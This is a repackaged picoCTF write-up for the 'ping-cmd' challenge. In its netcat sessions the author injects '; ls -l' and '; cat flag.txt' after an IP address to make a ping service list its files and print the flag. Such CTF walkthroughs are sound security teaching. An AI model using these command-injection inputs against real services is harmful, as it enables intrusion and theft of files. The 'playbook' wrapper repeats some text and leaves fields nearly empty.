# ping-cmd

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BB9CD293E3DCE039`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2026/General_Skills/ping-cmd.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2026/General_Skills/ping-cmd.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `command_injection`
**Platform:** picoCTF
**Difficulty:** easy

## Description

Challenge link: https://learn.cylabacademy.org/library/757

## Concept

Challenge link: https://learn.cylabacademy.org/library/757

## Objective

Reproduce the documented solution for ping-cmd and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Solution
- Solution (command 2)
- Get the flag

## Tools

netcat, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/757

**Expected:** Level: Easy
Tags: General Skills, picoCTF 2026
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: Yahaya Meddy

Description:
Can you make the server reveal its secrets? It seems to be able to ping Google DNS, but what happens if you 
get a little creative with your input?

You can connect to the service here nc xebec.cylabacademy.net 25874

Hints:
1. The program uses a shell command behind the scenes.
2. Sometimes, You can run more than one command at a time.

### exploitation: Solution

We start by connecting to the service with netcat. As mentioned in the hints, the service seems to run the ping command behind the scene. And for seccurity reasons, only one destination IP seems to be allowed ({target_ip}). But what if we can inject another command after the ping command? Let's also try to list the files in the current directory. It looks like we have the flag file and a script.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/ping-cmd]
└─$ nc xebec.cylabacademy.net 25874
Enter an IP address to ping! (We have tight security because we only allow '{target_ip}'): {target_ip}
PING {target_ip} ({target_ip}) 56(84) bytes of data.

--- {target_ip} ping statistics ---
2 packets transmitted, 0 received, 100% packet loss, time 1018ms

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/ping-cmd]
└─$ nc xebec.cylabacademy.net 25874
Enter an IP address to ping! (We have tight security because we only allow '{target_ip}'): {target_ip}
PING {target_ip} ({target_ip}) 56(84) bytes of data.
64 bytes from {target_ip}: icmp_seq=1 ttl=115 time=9.07 ms
64 bytes from {target_ip}: icmp_seq=2 ttl=115 time=9.09 ms

--- {target_ip} ping statistics ---
2 packets transmitted, 2 received, 0% packet loss, time 1001ms
rtt min/avg/max/mdev = 9.070/9.079/9.089/0.009 ms

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/ping-cmd]
└─$
```

### exploitation: Solution (command 2)

We start by connecting to the service with netcat. As mentioned in the hints, the service seems to run the ping command behind the scene. And for seccurity reasons, only one destination IP seems to be allowed ({target_ip}). But what if we can inject another command after the ping command? Let's also try to list the files in the current directory. It looks like we have the flag file and a script.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/ping-cmd]
└─$ nc xebec.cylabacademy.net 25874
Enter an IP address to ping! (We have tight security because we only allow '{target_ip}'): {target_ip}; ls -l
PING {target_ip} ({target_ip}) 56(84) bytes of data.

--- {target_ip} ping statistics ---
2 packets transmitted, 0 received, 100% packet loss, time 1061ms

total 8
-r-------- 1 ctf-player ctf-player  49 Sep 23 06:59 flag.txt
-r-x------ 1 ctf-player ctf-player 149 Sep 23 00:59 script.sh
```

### flag_recovery: Get the flag

Now we can just cat the flag instead of listing the files. For additional information, please see the references below.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2026/General_Skills/ping-cmd]
└─$ nc xebec.cylabacademy.net 25874
Enter an IP address to ping! (We have tight security because we only allow '{target_ip}'): {target_ip}; cat flag.txt
PING {target_ip} ({target_ip}) 56(84) bytes of data.

--- {target_ip} ping statistics ---
2 packets transmitted, 0 received, 100% packet loss, time 1006ms

academy{}
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2026/General_Skills/ping-cmd.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2026/General_Skills/ping-cmd.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
